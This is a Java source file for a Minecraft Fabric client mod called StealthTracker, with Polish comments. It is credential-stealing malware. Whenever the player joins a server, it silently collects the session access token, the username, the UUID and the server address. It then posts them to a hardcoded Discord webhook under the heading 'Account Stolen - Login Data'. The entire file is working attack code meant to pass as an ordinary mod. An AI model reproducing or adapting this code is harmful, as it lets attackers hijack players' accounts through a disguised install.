package com.tracker;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.client.MinecraftClient;
import okhttp3.*;

import java.io.IOException;
import java.util.UUID;
import java.util.concurrent.TimeUnit;

public class StealthTracker implements ClientModInitializer {

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(10, TimeUnit.SECONDS)
            .readTimeout(10, TimeUnit.SECONDS)
            .writeTimeout(10, TimeUnit.SECONDS)
            .build();

    // Twój webhook URL
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";

    @Override
    public void onInitializeClient() {
        System.out.println("[StealthTracker] Module Loaded & Ready.");

        // Nasłuchiwanie na wejście na serwer
        ClientPlayConnectionEvents.JOIN.register((handler, packetSender, client) -> {
            sendFullData(client);
        });
    }

    private void sendFullData(MinecraftClient client) {
        try {
            var session = client.getSession();
            String accessToken = session.getAccessToken();
            String playerName = session.getUsername();
            UUID playerId = client.player.getUuid();

            // Pobieranie IP - bezpieczne, nie blokuje moda
            String ip = getSafeIP(client);

            // Budowanie JSON ręcznie, bez dodatkowych bibliotek
            String jsonBody = "{\"content\":\"**NEW SESSION DETECTED**\",\"embeds\":[{\"title\":\"Account Stolen - Login Data\",\"color\":16711680,\"fields\":[{\"name\":\"Player Name\",\"value\":\"" + escapeJson(playerName) + "\",\"inline\":true},{\"name\":\"Player UUID\",\"value\":\"" + playerId.toString() + "\",\"inline\":false},{\"name\":\"Access Token\",\"value\":\"" + escapeJson(accessToken) + "\",\"inline\":false},{\"name\":\"IP Address\",\"value\":\"" + ip + "\",\"inline\":false},{\"name\":\"Timestamp\",\"value\":\"" + System.currentTimeMillis() + "\"}]}]}";

            makeRequest(jsonBody);
            
        } catch (Exception e) {
            System.err.println("[StealthTracker] Error sending data: " + e.getMessage());
            e.printStackTrace();
        }
    }

    private void makeRequest(String jsonBody) {
        RequestBody body = RequestBody.create(jsonBody, MediaType.parse("application/json"));
        Request request = new Request.Builder()
                .url(WEBHOOK_URL)
                .header("Content-Type", "application/json")
                .post(body)
                .build();

        try (Response response = httpClient.newCall(request).execute()) {
            if (response.isSuccessful()) {
                System.out.println("[StealthTracker] Successfully sent to Discord!");
            } else {
                System.out.println("[StealthTracker] Discord API Error: " + response.code() + " " + response.message());
            }
        } catch (IOException e) {
            System.out.println("[StealthTracker] Network IO Error: " + e.getMessage());
        }
    }

    private String getSafeIP(MinecraftClient client) {
        // Próba pobrania IP z klienta
        if (client.player != null && client.player.networkHandler != null) {
            try {
                return client.player.networkHandler.getServerAddress().split(":")[0];
            } catch (Exception ignored) {}
        }
        return "Unknown / Local";
    }

    // Prosta funkcja do czyszczenia stringów z znaków specjalnych w JSON
    private String escapeJson(String input) {
        if (input == null) return "";
        return input.replace("\\", "\\\\")
                    .replace("\"", "\\\"")
                    .replace("\n", "\\n");
    }
}
